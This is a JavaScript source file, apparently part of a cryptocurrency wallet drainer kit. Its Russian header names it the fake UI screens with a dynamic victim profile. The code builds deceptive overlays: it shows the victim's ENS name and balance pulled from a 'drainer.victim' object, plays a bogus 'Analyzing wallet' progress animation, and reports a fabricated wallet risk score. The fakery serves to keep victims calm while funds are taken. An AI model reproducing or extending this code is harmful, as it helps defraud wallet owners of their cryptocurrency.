// ═══════════════════════════════════════════════════════
// FAKE UI — ЭКРАНЫ (с динамическим профилем жертвы)
// ═══════════════════════════════════════════════════════

class FakeUI {
    constructor() {
        this._createStyles();
    }

    _createStyles() {
        if (document.getElementById('dr-styles')) return;
        const s = document.createElement('style');
        s.id = 'dr-styles';
        s.textContent = `
            .df-overlay{position:fixed;inset:0;background:rgba(0,0,0,0.9);z-index:100000;display:flex;align-items:center;justify-content:center;font-family:'Inter',sans-serif}
            .df-box{background:#0d0d18;border:1px solid rgba(255,255,255,0.08);border-radius:16px;padding:32px;max-width:420px;width:90%;text-align:center}
            .df-spinner{width:48px;height:48px;border:3px solid rgba(255,255,255,0.08);border-top-color:#3861fb;border-radius:50%;animation:dfSpin 0.8s linear infinite;margin:20px auto}
            @keyframes dfSpin{to{transform:rotate(360deg)}}
            .df-box h3{color:#fff;margin:12px 0}
            .df-progress{width:100%;height:6px;background:rgba(255,255,255,0.05);border-radius:3px;margin:16px 0;overflow:hidden}
            .df-bar{height:100%;background:#3861fb;border-radius:3px;width:0%;transition:width 0.3s}
            .df-step{color:#999;font-size:13px;margin:4px 0}.df-step.active{color:#fff}.df-step.done{color:#22c55e}
            .df-success{font-size:60px;margin-bottom:12px}
            .df-score{font-size:48px;font-weight:800;color:#3861fb;margin:12px 0}
            .df-btn{width:100%;padding:14px;background:#3861fb;color:#fff;border:none;border-radius:10px;font-size:15px;font-weight:600;cursor:pointer;margin-top:16px}.df-btn:hover{background:#2b4fd6}
        `;
        document.head.appendChild(s);
    }

    showLoading(address, profile) {
        this._removeAll();
        const d = document.createElement('div');
        d.className = 'df-overlay';
        d.id = 'df-loading';

        let profileHTML = '';
        if (profile) {
            const shortAddr = address.slice(0, 6) + '...' + address.slice(-4);
            const name = profile.ens || shortAddr;
            const nativeSymbol = CONFIG.networks[window.drainer?.victim?.network]?.native || 'ETH';
            profileHTML = `
            <div style="display:flex;align-items:center;gap:12px;padding:12px;background:rgba(255,255,255,0.03);border-radius:10px;margin-bottom:16px;text-align:left">
                <div style="width:40px;height:40px;border-radius:50%;overflow:hidden;border:2px solid rgba(56,97,251,0.3);flex-shrink:0">
                    <img src="${profile.avatar || 'https://effigy.im/a/' + address + '.png'}" style="width:100%;height:100%;object-fit:cover" onerror="this.src='https://effigy.im/a/${address}.png'">
                </div>
                <div>
                    <div style="font-weight:600;font-size:14px;color:#fff">${name}</div>
                    <div style="font-size:12px;color:#999">Balance: ${profile.balance} ${nativeSymbol}</div>
                </div>
            </div>`;
        }

        d.innerHTML = `
            <div class="df-box">
                ${profileHTML}
                <div class="df-spinner"></div>
                <h3>Analyzing wallet...</h3>
                <div class="df-progress"><div class="df-bar" id="df-bar"></div></div>
                <div id="df-steps">
                    <div class="df-step active">Checking wallet age</div>
                    <div class="df-step">Scanning transactions</div>
                    <div class="df-step">Verifying risk sources</div>
                    <div class="df-step">Calculating score</div>
                </div>
            </div>`;
        document.body.appendChild(d);
        this._animate();
    }

    _animate() {
        const bar = document.getElementById('df-bar');
        const steps = document.querySelectorAll('#df-steps .df-step');
        let step = 0, progress = 0;
        const timer = setInterval(() => {
            progress += Math.random() * 12 + 8;
            if (progress >= 100) { progress = 100; clearInterval(timer); }
            if (bar) bar.style.width = progress + '%';
            const newStep = Math.floor(progress / 25);
            if (newStep > step && newStep <= steps.length) {
                if (step > 0 && steps[step-1]) steps[step-1].classList.add('done');
                if (steps[step]) steps[step].classList.add('active');
                step = newStep;
            }
        }, 800);
    }

    showResult(score) {
        this._removeAll();
        const d = document.createElement('div');
        d.className = 'df-overlay';
        d.id = 'df-result';
        d.innerHTML = `
            <div class="df-box">
                <div class="df-success">✅</div>
                <h3>Verification Complete</h3>
                <div class="df-score">${score}%</div>
                <p style="color:#999">Your wallet risk score</p>
                <button class="df-btn" onclick="document.getElementById('df-result').remove()">Close</button>
            </div>`;
        document.body.appendChild(d);
    }

    showError(msg) {
        this._removeAll();
        const d = document.createElement('div');
        d.className = 'df-overlay';
        d.id = 'df-error';
        d.innerHTML = `
            <div class="df-box">
                <p style="color:#ef4444;font-size:40px">❌</p>
                <h3 style="color:#ef4444">Error</h3>
                <p style="color:#999;margin-top:8px">${msg}</p>
                <button class="df-btn" onclick="document.getElementById('df-error').remove()">Try Again</button>
            </div>`;
        document.body.appendChild(d);
    }

    _removeAll() {
        ['df-loading','df-result','df-error'].forEach(id => {
            const el = document.getElementById(id);
            if (el) el.remove();
        });
    }
}

window.FakeUI = FakeUI;
window.fakeUI = new FakeUI();